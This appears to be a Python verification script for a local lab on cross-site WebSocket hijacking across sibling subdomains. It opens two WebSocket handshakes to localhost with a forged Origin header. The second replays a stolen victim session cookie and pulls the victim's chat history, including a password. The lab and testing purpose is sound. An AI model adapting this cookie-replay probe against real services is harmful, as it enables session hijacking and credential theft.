"""Verify the CSWSH core of the SameSite sibling-domain lab, without a browser.

Simulates the two handshakes that matter:
  A) CROSS-SITE (no victim cookie / cookie dropped by SameSite=Strict)
     → server creates an anonymous guest session → empty history
  B) SAME-SITE   (victim cookie attached, e.g. via sibling-domain XSS)
     → server returns the victim's full chat history incl. the password

Both connect to 127.0.0.1:3100 with an explicit Host header (academy.lvh.me).
"""
import asyncio
import json

from aiohttp import ClientSession, WSMsgType

WS_URL = "ws://127.0.0.1:3100/chat"
HOST = "academy.lvh.me:3100"


async def probe(cookie_header: str | None) -> list[str]:
    headers = {"Host": HOST, "Origin": "http://cms-academy.lvh.me:3100"}
    if cookie_header:
        headers["Cookie"] = cookie_header
    out = []
    async with ClientSession() as sess:
        async with sess.ws_connect(WS_URL, headers=headers) as ws:
            await ws.send_str("READY")
            try:
                while True:
                    m = await asyncio.wait_for(ws.receive(), 2)
                    if m.type == WSMsgType.TEXT:
                        out.append(m.data)
                    elif m.type in (WSMsgType.CLOSE, WSMsgType.CLOSED, WSMsgType.ERROR):
                        break
            except asyncio.TimeoutError:
                pass
    return out


async def main():
    # A) cross-site: no cookie at all (SameSite=Strict drops it)
    cross = await probe(None)
    print("=== A) CROSS-SITE (no cookie) ===")
    for f in cross:
        print("  ", f)
    has_password = any("password is" in f for f in cross)
    print("   -> password leaked:", has_password)

    # B) same-site: the victim's cookie (as attached by the sibling XSS)
    victim_cookie = "session=victim-academy"
    same = await probe(victim_cookie)
    print("\n=== B) SAME-SITE (victim cookie) ===")
    for f in same:
        print("  ", f)
    leaked = [f for f in same if "password is" in f]
    print("   -> password leaked:", bool(leaked))
    if leaked:
        content = json.loads(leaked[0])["content"]
        print("   -> recovered:", content)


asyncio.run(main())